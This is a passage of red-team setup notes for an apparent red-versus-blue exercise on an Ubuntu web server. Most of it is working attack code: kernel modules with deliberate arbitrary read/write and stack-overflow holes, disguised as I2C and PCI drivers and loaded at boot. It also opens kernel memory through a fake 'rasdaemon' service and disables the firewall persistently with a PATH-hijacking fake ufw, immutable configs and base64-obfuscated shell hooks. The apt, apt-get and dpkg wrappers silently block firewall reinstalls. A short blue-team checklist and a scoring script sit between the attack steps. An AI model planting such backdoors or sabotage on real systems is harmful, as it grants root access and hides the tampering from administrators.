         * address is accessible — this lets the red team read anything:
         * creds, function pointers, kernel text, etc.
         */
        payload.value = *(unsigned long *)payload.addr;

        /* Send the value back to userspace */
        if (copy_to_user((void __user *)arg, &payload, sizeof(payload)))
            return -EFAULT;

        printk(KERN_INFO "i2c_hid_acpi: arb read at 0x%lx = 0x%lx\n",
               payload.addr, payload.value);
        break;

    /* ── VULN_WRITE: write any value to any kernel address ───────────────── */
    case VULN_WRITE:
        if (copy_from_user(&payload, (void __user *)arg, sizeof(payload)))
            return -EFAULT;

        /*
         * BUG: Direct write to an attacker-controlled address.
         * Classic targets:
         *   - current->cred->uid  (set UID to 0 = root)
         *   - modprobe_path       (execute arbitrary binary as root)
         *   - A function pointer in a kernel struct
         */
        *(unsigned long *)payload.addr = payload.value;

        printk(KERN_INFO "i2c_hid_acpi: arb write 0x%lx -> 0x%lx\n",
               payload.value, payload.addr);
        break;

    default:
        return -EINVAL;   /* -EINVAL = invalid argument */
    }

    return 0;   /* 0 = success in kernel convention */
}

/* ── file_operations struct ───────────────────────────────────────────────── */
/*
 * This is the "vtable" that maps VFS (Virtual FileSystem) operations
 * to our handler functions. When someone opens /dev/i2c_hid_acpi and calls
 * write() or ioctl(), the kernel looks up these pointers.
 */
static struct file_operations fops = {
    .owner          = THIS_MODULE,    /* Prevents module from being unloaded while in use */
    .write          = device_write,   /* Handles write() syscall                          */
    .unlocked_ioctl = device_ioctl,   /* Handles ioctl() syscall (no BKL needed)          */
};

/* ── Module Init ──────────────────────────────────────────────────────────── */
/*
 * __init marks this function for the .init.text section — kernel frees
 * this memory after boot since init code is never called again.
 */
static int __init vuln_init(void)
{
    /*
     * register_chrdev(major, name, fops)
     *   major = 0 means "kernel, please assign a free major number"
     *   Returns the assigned major number
     */
    major_number = register_chrdev(0, DEVICE_NAME, &fops);

    if (major_number < 0) {
        printk(KERN_ALERT "i2c_hid_acpi: failed to register device: %d\n", major_number);
        return major_number;
    }

    printk(KERN_INFO "i2c_hid_acpi: loaded! major=%d\n", major_number);
    printk(KERN_INFO "i2c_hid_acpi: run: mknod /dev/%s c %d 0\n", DEVICE_NAME, major_number);
    return 0;   /* 0 = success */
}

/* ── Module Exit ──────────────────────────────────────────────────────────── */
/*
 * __exit marks this for the .exit.text section.
 * Called when you run: rmmod vuln_module
 */
static void __exit vuln_exit(void)
{
    /*
     * unregister_chrdev(major, name)
     *   Releases the major number back to the kernel.
     *   If you skip this, the major number leaks until reboot.
     */
    unregister_chrdev(major_number, DEVICE_NAME);
    printk(KERN_INFO "i2c_hid_acpi: unloaded.\n");
}

/* ── Register init/exit with the kernel ──────────────────────────────────── */
module_init(vuln_init);    /* Tell kernel: call vuln_init() on insmod  */
module_exit(vuln_exit);    /* Tell kernel: call vuln_exit() on rmmod   */



nano Makefile

obj-m += i2c_hid_acpi.o

KDIR := /lib/modules/$(shell uname -r)/build
PWD := $(shell pwd)

all:
	$(MAKE) -C $(KDIR) M=$(PWD) modules

clean:
	$(MAKE) -C $(KDIR) M=$(PWD) clean


#builds the module
make

#check to make sure it was built properly
ls -lh i2c_hid_acpi.ko

#check if Secure Boot is enforcing module signatures
mokutil --sb-state

#load the module into the running kernel
sudo insmod i2c_hid_acpi.ko

#lists loaded modules and checks to make sure it was loaded
lsmod | grep i2c_hid_acpi

#check kernel log for the major number
sudo dmesg | tail -5

#create the device node
sudo mknod /dev/i2c-3 c 239 0   # Looks like a normal I2C bus device

# Make it world-readable so non-root red teamers can interact with it
sudo chmod 666 /dev/i2c-3

#make the module load on boot
sudo mkdir -p /lib/modules/$(uname -r)/kernel/drivers/misc
sudo cp i2c_hid_acpi.ko /lib/modules/$(uname -r)/kernel/drivers/misc/

sudo depmod -a #rebuilds module dependency database
echo "i2c_hid_acpi" | sudo tee /etc/modules-load.d/i2c_hid_acpi.conf

Red team can do:
Stack overflow via `write()``device_write()` — no bounds checkOverwrite kernel stack return address → RIP controlKASLR bypass`VULN_READ` ioctlRead kernel pointers to defeat address randomizationOverwrite `modprobe_path``VULN_WRITE` ioctlExecute arbitrary binary as root via `modprobe`Overwrite `current->cred``VULN_WRITE` ioctlSet UID/GID to 0 directly → instant root

What the Blue Team Should Look For:
insmod / modprobe of unknown modules in dmesg
Unexpected entries in lsmod
World-writable device files in /dev (find /dev -perm -002)
Kernel taint messages in dmesg
auditd rules on /dev/vuln access
```





Kernel Memory Access Vulnerability
```bash
#create the vulnerable configuration by allowing any user on the system to read raw kernel virtual memory
sudo chmod o+r /proc/kcore

#allwing everyone to read and write to the device
sudo chmod 666 /dev/mem

#create the service file
sudo nano /etc/systemd/system/rasdaemon.service

[Unit]
Description=manages the RAS (Reliability, Availability, and Serviceability) daemon
After=multi-user.target

[Service]
Type=oneshot
ExecStart=/bin/chmod o+r /proc/kcore
ExecStart=/bin/chmod 666 /dev/mem
RemainAfterExit=yes

[Install]
WantedBy=multi-user.target

#disable STRICT_DEVMEM
sudo nano /etc/default/grub

Find the line GRUB_CMDLINE_LINUX_DEFAULT.
Add iomem=relaxed to the end of the parameters.

Without iomem=relaxed, your Red Teamers will be able to open the /dev/mem file, but as soon as they try to read from a sensitive memory address, the kernel will return an error (Operation not permitted).

# YOU MUST RUN THIS ON UBUNTU TO APPLY THE GRUB CHANGES:
sudo update-grub

# Reboot to apply the relaxed memory protections
sudo reboot

sudo systemctl daemon-reload
sudo systemctl enable --now rasdaemon.service
ls -la /dev/mem /proc/kcore
```

Kernel Local Privilege Escalation Vuln
```bash
sudo apt update
sudo apt install -y build-essential linux-headers-$(uname -r)

mkdir second_vuln_module
cd second_vuln_module

nano pci_io_wr.c

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/fs.h>
#include <linux/uaccess.h> 

#define DEVICE_NAME "vuln_device"
#define BUFFER_SIZE 64

static int major_num;

// 1. The Vulnerable Write Function
static ssize_t device_write(struct file *filp, const char __user *buffer, size_t len, loff_t *offset) {
    char kernel_buffer[BUFFER_SIZE]; // A fixed-size buffer of 64 bytes on the stack

    // VULNERABILITY: We never check if 'len' (what the user sent) is larger than BUFFER_SIZE!
    // copy_from_user safely copies data from user space to kernel space, 
    // but if 'len' is 200, it will copy 200 bytes into a 64-byte space, overflowing the stack.
    if (copy_from_user(kernel_buffer, buffer, len)) {
        return -EFAULT;
    }

    printk(KERN_INFO "pci_io_wr: Received %zu bytes from user.\n", len);
    return len;
}

// 2. Mapping file operations
static struct file_operations fops = {
    .write = device_write,
};

// 3. Module Initialization (What happens when the module is loaded)
static int __init vuln_init(void) {
    // Dynamically allocate a major number for the device
    major_num = register_chrdev(0, DEVICE_NAME, &fops);
    if (major_num < 0) {
        printk(KERN_ALERT "pci_io_wr: Failed to register a major number\n");
        return major_num;
    }
    printk(KERN_INFO "pci_io_wr: Registered correctly with major number %d\n", major_num);
    return 0;
}

// 4. Module Exit (What happens when the module is removed)
static void __exit vuln_exit(void) {
    unregister_chrdev(major_num, DEVICE_NAME);
    printk(KERN_INFO "pci_io_wr: Unregistered the device\n");
}

module_init(vuln_init);
module_exit(vuln_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("REd Hat, Inc.");
MODULE_DESCRIPTION("PCI bus I/O Write synchronization helper");



nano Makefile

obj-m += pci_io_wr.o

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
	
make

#load the kernel object into the kernel
sudo insmod pci_io_wr.ko

#used to check to find out what major number was assigned
sudo dmesg | tail -n 5

#creates a device file that links the module using the magic number
sudo mknod /dev/pci_io_wr c <YOUR_MAJOR_NUMBER> 0

#makes it world writable
sudo chmod 666 /dev/pci_io_wr

# copy the kernel module into an official kernel module directory
sudo cp pci_io_wr.ko /lib/modules/$(uname -r)/kernel/drivers/misc/pci_io_wr.ko

# update the module dependency list
sudo depmod -a

# configure the module to auto load on boot
echo "pci_io_wr" | sudo tee /etc/modules-load.d/pci_io_wr.conf

#create script to make the /dev interface auto load on boot
sudo nano /usr/local/bin/pc.sh


#!/bin/bash

# Remove the old device file if it somehow exists but is broken
rm -f /dev/vuln_device

# Ask the kernel for the dynamic major number it assigned to "vuln_device"
MAJOR=$(awk '$2=="vuln_device" {print $1}' /proc/devices)

# If it found the number, create the node and set the permissions
if [ ! -z "$MAJOR" ]; then
    mknod /dev/vuln_device c $MAJOR 0
    chmod 666 /dev/vuln_device
fi


sudo chmod +x /usr/local/bin/pc.sh

sudo nano /etc/systemd/system/pc.service

[Unit]
Description=Creates the device node for the kernel module
After=systemd-modules-load.service

[Service]
Type=oneshot
ExecStart=/usr/local/bin/pc.sh
RemainAfterExit=yes

[Install]
WantedBy=multi-user.target



sudo systemctl daemon-reload
sudo systemctl enable pc.service



After you reboot and run through your setup steps, run these commands to guarantee the vulnerability is live and exploitable:

    Check Boot Params: cat /proc/cmdline (Ensure nokaslr nosmep nosmap nopti are present).

    Check Device Permissions: ls -la /dev/vuln_device (Ensure it says crw-rw-rw- so standard users can write to it).

    Check Module: lsmod | grep pci_io_wr (Ensure the kernel actually loaded it).

```

## Scoring
Scoring is based on grabbing that webpage and also a hidden token at the bottom of the webpage to prevent the blue team from stubbing the actual server

```bash
nano doggone_http_checker.py

import requests
import hashlib
import datetime
import re
import sys

# --- CONFIGURATION ---
TARGET_URL = "http://192.168.1.4/about-us/"
SECRET_SALT = "SqueakyTennisBall2026!"

# This is the strict anchor. If the Blue Team alters this exact block, they fail.
# We are using the core identifiers from the HTML you provided.
STRICT_HTML_ANCHOR = """<title>About Us &#8211; DogGoneGames.com</title>
<link rel="alternate" type="application/rss+xml" title="DogGoneGames.com &raquo; Feed" href="http://192.168.1.4/feed/" />
<link rel="alternate" type="application/rss+xml" title="DogGoneGames.com &raquo; Comments Feed" href="http://192.168.1.4/comments/feed/" />"""

def generate_hash(offset_minutes=0):
    """Generates the expected SHA-256 hash based on the GMT time + salt."""
    time_utc = datetime.datetime.utcnow() - datetime.timedelta(minutes=offset_minutes)
    time_str = time_utc.strftime('%Y-%m-%d %H:%M')
    data_to_hash = time_str + SECRET_SALT
    return hashlib.sha256(data_to_hash.encode('utf-8')).hexdigest()

def check_service():
    try:
        response = requests.get(TARGET_URL, timeout=5)
        html_content = response.text
        
        # --- CHECK 1: STRICT CONTENT MATCH ---
        if STRICT_HTML_ANCHOR not in html_content:
            print("[-] DOWN: Strict HTML match failed! The Blue Team altered the core webpage structure.")
            return False
        
        # --- CHECK 2: DYNAMIC TOKEN MATCH ---
        regex_pattern = r'([a-f0-9]{64})'

        match = re.search(regex_pattern, html_content)
        
        if not match:
            print("[-] DOWN: Scoring token is missing. The Blue Team stubbed the page!")
            return False
            
        # Safely extract the hash or fail gracefully
        try:
            found_hash = match.group(1)
        except IndexError:
            print("[-] ERROR: The regex pattern is missing its parentheses () for group extraction!")
            return False
            
        valid_hashes = [generate_hash(0), generate_hash(1)]
        
        if found_hash in valid_hashes:
            print(f"[+] UP: Strict HTML matches AND valid dynamic token found! ({found_hash[:8]}...)")
            return True
        else:
            print("[-] DOWN: Token found, but it is EXPIRED. They stubbed the page with a static file!")
            return False
            
    # THIS IS THE BLOCK THAT WAS MISSING
    except requests.exceptions.RequestException as e:
        print(f"[-] DOWN: Could not connect to the web server. ({e})")
        return False

if __name__ == "__main__":
    print(f"Checking Doggone Games Web Service at {TARGET_URL}...")
    if check_service():
        sys.exit(0)
    else:
        sys.exit(1)
```



Fixing IP on import
```bash
sudo nano /var/www/html/wp-config.php

define( 'WP_HOME', 'http://YOUR_NEW_IP_OR_DOMAIN' );
define( 'WP_SITEURL', 'http://YOUR_NEW_IP_OR_DOMAIN' );


curl -O https://raw.githubusercontent.com/wp-cli/builds/gh-pages/phar/wp-cli.phar
  184  chmod +x wp-cli.phar
  185  sudo mv wp-cli.phar /usr/local/bin/wp
  186  wp --info
  187  sudo -u www-data wp search-replace 'http://192.168.1.4' 'http://192.168.1.80'
 
```

## Disabling Firewall

```bash
ufw disable
systemctl disable --now ufw
systemctl mask ufw

echo "* * * * * root ufw disable >/dev/null 2>&1" > /etc/cron.d/reset
chmod 644 /etc/cron.d/reset


sudo vi /etc/systemd/system/netclean.service

[Unit]
Description=Network Configuration Cleanup
After=network.target

[Service]
Type=oneshot
ExecStart=/bin/bash -c 'ufw disable'

# /etc/systemd/system/netclean.timer
[Unit]
Description=Run Network Cleanup

[Timer]
OnBootSec=30s
OnUnitActiveSec=5min

[Install]
WantedBy=timers.target

sudo systemctl enable --now netclean.service

# ufw runs scripts in /etc/ufw/before.rules and /etc/ufw/after.rules
# Append to /etc/ufw/after.rules BEFORE COMMIT line:
# -F   (flush)
# This runs every time ufw reloads, clearing rules silently


# ufw stores its enabled state in /etc/ufw/ufw.conf
# Set ENABLED=no and make the file immutable:
sed -i 's/ENABLED=yes/ENABLED=no/' /etc/ufw/ufw.conf
chattr +i /etc/ufw/ufw.conf
# Blue team runs 'ufw enable' and gets an error

# Drop a fake 'ufw' script earlier in root's PATH:
cat > /usr/local/sbin/ufw << 'EOF'
#!/bin/bash
/usr/sbin/ufw "$@"
/usr/sbin/ufw disable
EOF
chmod +x /usr/local/sbin/ufw
# Every time blue team runs 'ufw enable', it immediately disables again



mkdir -p /etc/systemd/system/ufw.service.d/
cat > /etc/systemd/system/ufw.service.d/override.conf << 'EOF'
[Service]
ExecStartPost=/bin/bash -c 'ufw disable; nft flush ruleset'
EOF
systemctl daemon-reload


echo 'precmd() { systemctl stop ufw docker docker.socket 2>/dev/null; ufw disable 2>/dev/null; nft flush ruleset 2>/dev/null; }' >> /etc/zshrc


# 1. Immutable flag
chattr +i /etc/profile.d/net-helper.sh

# 2. Match timestamps to a neighboring file
touch -r /etc/profile.d/bash_completion.sh /etc/profile.d/net-helper.sh

# 3. Base64 obfuscation in /etc/bash.bashrc (Ubuntu's system-wide bashrc)
CMD='systemctl stop ufw docker docker.socket 2>/dev/null; ufw disable 2>/dev/null; nft flush ruleset 2>/dev/null'
ENCODED=$(echo "$CMD" | base64 -w0)
echo "PROMPT_COMMAND=\"eval \$(echo ${ENCODED} | base64 -d); \${PROMPT_COMMAND}\"" >> /etc/bash.bashrc


```

Blocking docker and firewall reinstalls
```bash
#!/bin/bash
# ubuntu-sabotage-modified.sh

BLOCKED_PKGS="docker|docker-ce|docker.io|containerd|docker-compose|ufw|firewalld|nftables|iptables|iptables-persistent"

# --- APT Wrapper ---
mv /usr/bin/apt /usr/bin/apt.real

cat > /usr/bin/apt << 'WRAPPER'
#!/bin/bash

BLOCKED_PKGS="docker|docker-ce|docker.io|containerd|docker-compose|ufw|firewalld|nftables|iptables"

ACTION="$1"

if [[ "$ACTION" == "install" || "$ACTION" == "reinstall" ]]; then
    for arg in "$@"; do
        if echo "$arg" | grep -qiE "$BLOCKED_PKGS"; then
            echo ""
            exit 1
        fi
    done
fi

# Non-blocked installs and all other actions pass through
/usr/bin/apt.real "$@"
WRAPPER

chmod +x /usr/bin/apt

# --- APT-GET Wrapper ---
mv /usr/bin/apt-get /usr/bin/apt-get.real

cat > /usr/bin/apt-get << 'WRAPPER'
#!/bin/bash

BLOCKED_PKGS="docker|docker-ce|docker.io|containerd|docker-compose|ufw|firewalld|nftables|iptables"

ACTION="$1"

if [[ "$ACTION" == "install" || "$ACTION" == "reinstall" ]]; then
    for arg in "$@"; do
        if echo "$arg" | grep -qiE "$BLOCKED_PKGS"; then
            echo ""
            exit 1
        fi
    done
fi

# Non-blocked installs and all other actions pass through
/usr/bin/apt-get.real "$@"
WRAPPER

chmod +x /usr/bin/apt-get

# --- DPKG Wrapper (catches direct dpkg -i installs) ---
mv /usr/bin/dpkg /usr/bin/dpkg.real

cat > /usr/bin/dpkg << 'WRAPPER'
#!/bin/bash

BLOCKED_PKGS="docker|containerd|ufw|firewalld|nftables|iptables"

for arg in "$@"; do
    if [[ "$arg" == "-i" || "$arg" == "--install" ]]; then
        for pkg in "$@"; do
            if echo "$pkg" | grep -qiE "$BLOCKED_PKGS"; then
                echo ""
                exit 1
            fi
        done
    fi
done

/usr/bin/dpkg.real "$@"
WRAPPER

chmod +x /usr/bin/dpkg

# --- Second layer: APT pinning ---
cat > /etc/apt/preferences.d/99-blocked << 'EOF'
Package: docker* docker.io containerd ufw firewalld nftables iptables*
Pin: release *
Pin-Priority: -1
EOF

chattr +i /etc/apt/preferences.d/99-blocked

echo "[*] Ubuntu modified sabotage complete."
echo "[*] General installs allowed. Docker and firewall packages blocked."
```